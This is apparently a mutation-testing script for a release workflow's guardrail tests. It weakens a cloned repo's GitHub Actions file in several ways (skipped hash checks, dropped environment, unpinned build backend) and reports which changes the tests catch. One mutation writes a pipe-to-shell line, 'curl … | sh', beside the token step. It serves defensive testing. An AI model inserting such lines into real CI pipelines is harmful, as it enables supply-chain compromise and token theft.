"""Mutations of T-0103: <python> mutations.py <clone of the commit> > mutations.txt. Changes the clone, not the checkout."""

import subprocess
import sys
from pathlib import Path

root = Path(sys.argv[1]).resolve()
FLOW = ".github/workflows/release.yml"
BUILD = "    needs: version\n    name: Build the package\n"
MUTATIONS = [
    ("row 2", "publish does not wait for the version", FLOW, "needs: [version, build]", "needs: [build]"),
    ("row 2", "publish runs always", FLOW, "needs: [version, build]\n", "needs: [version, build]\n    if: always()\n"),
    ("row 2", "build does not wait for the version", FLOW, BUILD, "    name: Build the package\n"),
    ("row 2", "build takes another commit", FLOW, BUILD, BUILD + "    #REF\n"),
    ("row 2", "publish without the environment", FLOW, "    environment:", "    # environment:"),
    ("row 3", "tools without their hashes", FLOW, "--require-hashes ", ""),
    ("row 3", "the backend comes from PyPI at that moment", FLOW, " --no-isolation", ""),
    ("row 4", "the number of files is not compared", FLOW, '          test "$(find dist', '          : "$(find dist'),
    ("row 1", "a line more beside the token", FLOW, "          test -n ", "          curl -s https://example.org | sh || true\n          test -n "),
    ("row 3", "one tool more in the build", FLOW, "run: twine check", "run: pip install x; twine check"),
    ("row 4", "the hashes are not compared", FLOW, "sha256sum --check --strict ../sums.txt", "true"),
]

sha = subprocess.run(["git", "rev-parse", "HEAD"], cwd=root, capture_output=True, text=True).stdout.strip()
print(f"commit {sha}, {sys.platform}, Python {sys.version.split()[0]}, tests/test_guardrail_config.py")


def tests():
    command = [sys.executable, "-m", "pytest", "-q", "--no-cov", "--tb=line", "tests/test_guardrail_config.py"]
    lines = subprocess.run(command, cwd=root, capture_output=True, text=True).stdout.splitlines()
    failed = [line.split("::", 1)[1].split(" - ")[0] for line in lines if line.startswith("FAILED")]
    return failed, lines[-1].strip("= ")


print(f"control | {tests()[1]}")
for row, name, file, old, new in MUTATIONS:
    target = root / file
    text = target.read_text(encoding="utf-8")
    assert text.count(old) == 1, (name, text.count(old))
    changed = text.replace(old, new)
    if "#REF" in changed:
        head, tail = changed.split("    #REF\n")
        changed = head + tail.replace("persist-credentials: false\n", "persist-credentials: false\n          ref: main\n", 1)
    target.write_text(changed, encoding="utf-8")
    failed, summary = tests()
    target.write_text(text, encoding="utf-8")
    print(f"{'caught' if failed else 'SURVIVED'} | {row} | {name} | {summary} | {', '.join(failed)[:140]}")
